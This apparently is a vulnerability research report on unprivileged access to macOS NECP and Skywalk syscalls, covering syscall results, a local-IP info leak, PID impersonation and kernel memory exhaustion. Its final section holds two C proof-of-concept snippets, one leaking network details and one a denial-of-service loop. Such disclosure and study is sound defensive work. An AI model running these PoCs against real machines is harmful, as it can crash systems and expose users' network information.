# Phase 7.7: Skywalk Network Syscall Probing — MacBook Neo (A18 Pro)

**Date:** 2026-03-13
**Target:** MacBook Neo (Mac17,5), A18 Pro (t8140), macOS 26.3.2 (25D2140)
**Tools:** `tools/custom/skywalk-probe/skywalk_neo_probe`, `necp_deep_neo`
**Artifacts:** `artifacts/skywalk-probe/`

## Summary

Systematic probing of all 12 Skywalk syscalls (nexus/channel), 5 NECP syscalls, and vsock from unprivileged userspace on the A18 Neo. Key findings:

1. **Skywalk nexus/channel subsystem**: Properly locked down — `__nexus_open()` returns EOPNOTSUPP, requires root
2. **NECP (Network Extension Control Policy)**: Significant unprivileged attack surface confirmed on Neo, matching M5 Air findings
   - **Info leak**: Local IP address, interface UUIDs, policy IDs leaked via LIST (222 bytes)
   - **Domain/account string echo**: COPY returns raw domain/account strings stored in kernel memory
   - **PID impersonation**: Arbitrary PIDs accepted in client parameters (0=kernel, 1=launchd)
   - **Resource exhaustion**: 72,758 clients/sec, ~35MB/sec kernel memory consumption
   - **No rate limiting**: 401,284 open/close cycles per second, unlimited clients per fd
3. **vsock**: Socket creation blocked (ENOTSUP) — not running in VM, expected behavior
4. **Syscalls 518/519**: Return EPERM (not ENOSYS) — privileged but present, undocumented

## Detailed Findings

### 1. Skywalk Nexus Syscalls (506-512)

All 7 nexus syscalls are properly gated against unprivileged access:

| Syscall | Name | Error | Interpretation |
|---------|------|-------|----------------|
| 506 | `__nexus_open` | EOPNOTSUPP (45) via wrapper, EINVAL (22) raw | Root required |
| 507 | `__nexus_register` | EINVAL (22) | Needs valid controller fd |
| 508 | `__nexus_deregister` | ENOTSUP (19) | Needs valid controller fd |
| 509 | `__nexus_create` | ENOTSUP (19) | Needs valid controller fd |
| 510 | `__nexus_destroy` | EINVAL (22) | Needs valid controller fd |
| 511 | `__nexus_get_opt` | ENOTSUP (19) | Needs valid controller fd |
| 512 | `__nexus_set_opt` | ENOTSUP (19) | Needs valid controller fd |

**`os_nexus_controller_create()`** returns a non-NULL userspace object (0x103746e00), but this is a userspace wrapper that fails when attempting kernel operations via `__nexus_open()`. The kernel-side nexus controller requires root/entitlements to create.

### 2. Skywalk Channel Syscalls (513-517)

All 5 channel syscalls are properly gated:

| Syscall | Name | Error | Interpretation |
|---------|------|-------|----------------|
| 513 | `__channel_open` | EINVAL (22) / ENOTSUP (19) | Needs valid nexus UUID |
| 514 | `__channel_get_info` | ENOTSUP (19) | Needs valid channel fd |
| 515 | `__channel_sync` | EINVAL (22) | Needs valid channel fd |
| 516 | `__channel_get_opt` | EINVAL (22) | Needs valid channel fd |
| 517 | `__channel_set_opt` | EINVAL (22) | Needs valid channel fd |

Channel open with special port values (0xFFFF, 0xFFFFFFFF) returns EOPNOTSUPP instead of EINVAL — different validation path for high port numbers.

**`os_channel_attr_create()`** returns a valid userspace attribute object. The userspace Skywalk API can initialize objects but cannot complete kernel operations.

### 3. NECP Syscalls (501-505)

#### 3.1 necp_open (501) — FULLY ACCESSIBLE

```
necp_open(): fd=3, no errors, no entitlement check
100/100 multiple opens succeeded
401,284 open/close cycles per second
```

No per-process limit, no rate limiting, no entitlement requirement.

**Current system state (baseline):**
- 13 active NECP sessions
- 119 client FDs
- 147 clients
- 621 socket policies (203 non-app)
- 29 nexus flows, 2 socket flows
- 5 arenas

#### 3.2 necp_client_action (502) — Partially Accessible

| Action | Code | Result | Description |
|--------|------|--------|-------------|
| ADD | 1 | SUCCESS | Create kernel-side NECP client |
| REMOVE | 2 | SUCCESS | Remove NECP client |
| COPY | 3 | SUCCESS | Copy client state (returns raw params) |
| LIST | 4 | SUCCESS | List with 222-byte routing/policy TLV |
| APPLY | 5 | EPERM | Apply policy — BLOCKED |
| 6-9 | various | ENOENT | Need valid client/resource |
| 10 | | ENOTSUP | Not supported |
| 11 | | ENOENT | Need valid resource |
| 14 | | ENOENT | Need valid resource |
| 16 | | ENOENT | Need valid resource |
| 18 | | SUCCESS | **MYSTERY: succeeds silently, no visible effect** |
| 19 | | ENOENT | Need valid resource |
| 20 | | EPERM | Privileged action |
| 22 | | ENOENT | Need valid resource |
| 23 | | EPERM | Privileged action |
| 25 | | EAUTH | Authentication required |
| 26 | | ENOENT | Need valid resource |
| 27 | | ENOTSUP | Not supported |

**Action 5 (APPLY) is the critical gate** — if accessible, an attacker could modify network routing policy system-wide.

**Action 18 mystery**: Returns 0 with no visible data or side effects. Repeatable. Does not affect LIST output. May be a no-op handler or internal state flag. Requires kernel tracing (dtrace/kdebug) to understand.

#### 3.3 necp_match_policy (503) — BLOCKED

All condition types return either EINVAL or EOPNOTSUPP on Neo:
- APPLICATION, REAL_APPLICATION, LOCAL_ADDR, REMOTE_ADDR → EOPNOTSUPP (45)
- IF_TYPE, PID, UID, TRAFFIC_CLASS, ENTITLEMENT, SIGNING_IDENTIFIER → EINVAL (22)

**This is a DIFFERENCE from M5 Air**, where necp_match_policy returned policy data. On Neo, this syscall appears to have additional restrictions.

#### 3.4 necp_session_open (504) — BLOCKED

All flag combinations (0-31, plus 0x100/0x200/0x1000) return EINVAL.

**This is also different from M5 Air**, where session open succeeded. Neo has stricter NECP session access.

#### 3.5 necp_session_action (505) — NOT TESTED (session open blocked)

### 4. NECP Data Leak — Local Network Information

The LIST response (222 bytes) contains a TLV structure that leaks:

```
TLV Structure (222 bytes):
  offset=  0 type=  7 len=   4  — Header/version (0x24001000)
  offset=  9 type=  1 len=  16  — Client UUID
  offset= 30 type=  2 len=   4  — Status (0)
  offset= 39 type=  5 len=   4  — Result: 5 (NECP_CLIENT_RESULT_INTERFACE)
  offset= 48 type= 10 len=   4  — Interface flags (0xdc050000)
  offset= 57 type=218 len=   1  — Unknown (0x64 = 100)
  offset= 63 type=212 len=  28  — sockaddr_in: 192.168.0.1 ← LOCAL IP LEAKED
  offset= 96 type=  6 len=  20  — Interface UUID #1 + index
  offset=121 type=  6 len=  20  — Interface UUID #2 + index
  offset=146 type=  8 len=   8  — Routing info
  offset=159 type= 17 len=   4  — Policy ID: 4421
  offset=168 type=  6 len=  20  — Interface UUID #3 + index
  offset=193 type=  9 len=  24  — Nexus info
```

**Leaked data:**
- Local IP address: `192.168.0.1`
- 3 network interface UUIDs with indices
- Network policy ID (4421)
- Interface flags and routing info

### 5. NECP Domain/Account String Echo

When adding a client with domain and account TLV parameters, the COPY action returns the raw strings from kernel memory:

```
ADD(domain="apple.com", account="test-account"): ACCEPTED
COPY response (33 bytes):
  03 0a000000 6170706c652e636f6d00  ← type=3 len=10 "apple.com\0"
  04 0d000000 746573742d6163636f756e7400  ← type=4 len=13 "test-account\0"
```

This confirms kernel stores arbitrary user-supplied strings in NECP client objects and echoes them back. Combined with PID impersonation, this could be used to inject misleading data into other NECP consumers.

### 6. NECP TLV Parameter Acceptance

**ALL 32 TLV parameter types (0-31) accepted** without validation. The kernel stores whatever type/value pairs are provided.

- Maximum single TLV value size: **256 bytes** (1024+ returns EINVAL)
- Multi-TLV chains: 10+ TLVs in a single ADD accepted
- Maximum total parameter size per client: ~270 bytes practical limit

### 7. NECP PID Impersonation

Any PID value is accepted in the APPLICATION parameter:

| PID | Identity | Result |
|-----|----------|--------|
| 0 | kernel_task | ACCEPTED |
| 1 | launchd | ACCEPTED |
| 2 | kextcache | ACCEPTED |
| 100 | arbitrary | ACCEPTED |
| 999 | arbitrary | ACCEPTED |
| 65535 | arbitrary | ACCEPTED |

All return identical routing data — the kernel evaluates policy based on the actual calling process, not the parameter PID. However, the PID is stored kernel-side. If any NECP consumer trusts client PID parameters (confused deputy), this is exploitable.

### 8. NECP Resource Exhaustion

| Metric | Value |
|--------|-------|
| necp_open rate | 401,284 open/close per sec |
| Client ADD rate | 72,758 clients/sec |
| Estimated kernel alloc per client | ~512 bytes |
| Sustained memory consumption | ~35 MB/sec |
| 10-minute sustained attack | ~21 GB kernel memory |

No per-process caps, no rate limiting, no memory pressure feedback.

### 9. vsock Interface

| Test | Result |
|------|--------|
| `net.vsock.sendspace` | 524288 (512KB) |
| `net.vsock.recvspace` | 524288 (512KB) |
| `net.vsock.pcbcount` | 0 |
| `socket(AF_VSOCK, SOCK_STREAM)` | ENOTSUP (not a VM guest) |
| `socket(AF_VSOCK, SOCK_DGRAM)` | Protocol not supported |

vsock is present in the kernel but not usable on bare metal. On a Virtualization.framework guest, vsock would provide a cross-VM communication channel. Not an attack surface on the host.

### 10. IOSkywalk IOKit Services

| Class | Instances | Access |
|-------|-----------|--------|
| IOSkywalkNetworkBSDClient | 4 | All types: BadArgument |
| IOSkywalkEthernetInterface | 4 | All types: NotPrivileged (0xe00002bc) |
| IOSkywalkNetworkInterface | 4 | All types: NotPrivileged (0xe00002bc) |
| IOSkywalkPacketQueue | 0 | — |
| IOSkywalkPacketBufferPool | 0 | — |

All IOKit Skywalk services properly gate unprivileged access. The 4 EthernetInterface instances correspond to: en0 (WiFi STA), ap1 (Hotspot), awdl0 (AWDL), and llw0 (Low Latency WLAN).

### 11. Skywalk sysctls

All read-only from unprivileged:
- `kern.skywalk.verbose` = 0 (write attempt → EPERM)
- `kern.skywalk.flowswitch.rx_agg_tcp` = 16384 (TCP RX aggregation)
- `kern.skywalk.flowswitch.gso_mtu` = 16384 (GSO MTU)
- `kern.skywalk.flowswitch.ip_reass` = 2 (IP reassembly enabled)
- `kern.skywalk.flowswitch.ipfm_frag_ttl` = 60 sec (fragment lifetime)
- `kern.skywalk.flowswitch.flow_route_expire` = 600 sec (route cache)

Per-interface fragment counts all 0 (no active fragmentation).

### 12. Unknown Syscalls 518-519

Both return EPERM (Operation not permitted), NOT ENOSYS (Function not implemented). These are valid syscalls with privilege checks, possibly:
- `__nexus_flow_add` / `__nexus_flow_del` (from libsystem_kernel symbols `__os_nexus_flow_add`, `__os_nexus_flow_del`)

## Neo vs M5 Air Comparison

| Feature | Neo (A18 Pro) | M5 Air |
|---------|---------------|--------|
| necp_open (501) | ✅ works | ✅ works |
| necp_client_action (502) | ✅ ADD/REMOVE/LIST/COPY | ✅ same |
| necp_match_policy (503) | ❌ EOPNOTSUPP/EINVAL | ✅ returned policy data |
| necp_session_open (504) | ❌ EINVAL all flags | ✅ worked |
| Client creation rate | 72,758/sec | 56,440/sec |
| IP leak in LIST | ✅ 192.168.0.1 | ✅ 192.168.0.1 |
| PID impersonation | ✅ all PIDs | ✅ all PIDs |
| __nexus_open | EOPNOTSUPP | EOPNOTSUPP |
| vsock | ENOTSUP | not tested |

**Key difference**: necp_match_policy and necp_session_open are MORE restricted on Neo than M5 Air. This could be due to macOS version differences (25D2140 vs 25D2128) or hardware-specific policy.

## Security Assessment

### High Severity
1. **NECP kernel resource exhaustion** (DoS): Any unprivileged process can consume ~35MB/sec kernel memory with no rate limiting. 10-minute sustained attack exceeds available RAM (8GB). No jetsam protection for kernel memory.

2. **NECP local network info leak**: Local IP addresses, interface UUIDs, and policy IDs are accessible to any process. Useful for fingerprinting, network mapping, and bypassing privacy protections.

### Medium Severity
3. **NECP PID impersonation**: Arbitrary PIDs stored kernel-side in NECP client objects. Confused deputy risk if any NECP consumer trusts these values.

4. **NECP domain/account string storage**: Kernel stores and echoes arbitrary strings from user TLV parameters. Combined with PID impersonation, could poison NECP state for other consumers.

### Low Severity
5. **Action 18 mystery**: Succeeds without visible effects. Needs kernel tracing to determine if it has hidden state changes.

6. **Syscalls 518/519**: Privileged but present — potential escalation targets if a path to root is found.

### Not Vulnerable
- Skywalk nexus/channel subsystem — properly root-gated
- IOSkywalk IOKit services — properly privilege-gated
- vsock — not available on bare metal
- Skywalk sysctls — read-only from unprivileged

## Reproduction

### NECP Info Leak PoC
```c
#include <sys/syscall.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    int fd = syscall(501, 0, 0);
    char cid[16] = {0}, params[16] = {0};
    params[0] = 1; *(int*)(params+1) = 4; *(int*)(params+5) = getpid();
    syscall(502, fd, 1, cid, 16, params, 9);
    char buf[4096] = {0};
    long n = syscall(502, fd, 4, cid, 16, buf, 4096);
    // buf[68..71] = local IP address
    printf("Local IP: %u.%u.%u.%u\n",
           (uint8_t)buf[68], (uint8_t)buf[69], (uint8_t)buf[70], (uint8_t)buf[71]);
    close(fd);
}
```

### NECP DoS PoC (controlled)
```c
int fd = syscall(501, 0, 0);
for (int i = 0; i < 100000; i++) {
    char cid[16] = {0}, params[270];
    memset(params, 0, sizeof(params));
    params[0] = 3; *(int*)(params+1) = 256; // domain with 256 bytes
    syscall(502, fd, 1, cid, 16, params, 261);
}
// ~51MB kernel memory consumed, not reclaimed until fd closed
```

## NECP Policy Analysis

Active NECP policy state on the system:
- **621 socket policies** (203 non-app) — these determine network access for all processes
- **13 sessions** — from system daemons (nehelper, mDNSResponder, symptomsd, etc.)
- **Action 5 (APPLY)** is the critical gate preventing unprivileged policy modification

The 621 policies are NOT individually enumerable from unprivileged — necp_match_policy returns EOPNOTSUPP on Neo. However, the LIST response includes a policy_id (4421 in our test), confirming policies exist and are being evaluated.

## Blocked by SIP
- Cannot trace NECP kernel code paths (dtrace probes stripped)
- Cannot determine action 18 kernel behavior without kdebug
- Cannot inspect NECP session internals

## Files Produced
- `findings/os/skywalk-syscall-probing.md` (this document)
- `artifacts/skywalk-probe/skywalk_neo_probe_output.txt`
- `artifacts/skywalk-probe/necp_deep_output.txt`
- `artifacts/skywalk-probe/necp_deep_neo-2026-03-13-134549.ips` (tool crash, not kernel)
- `artifacts/skywalk-probe/skywalk-necp-analysis.json`
- `tools/custom/skywalk-probe/skywalk_neo_probe.c`
- `tools/custom/skywalk-probe/necp_deep_neo.c`
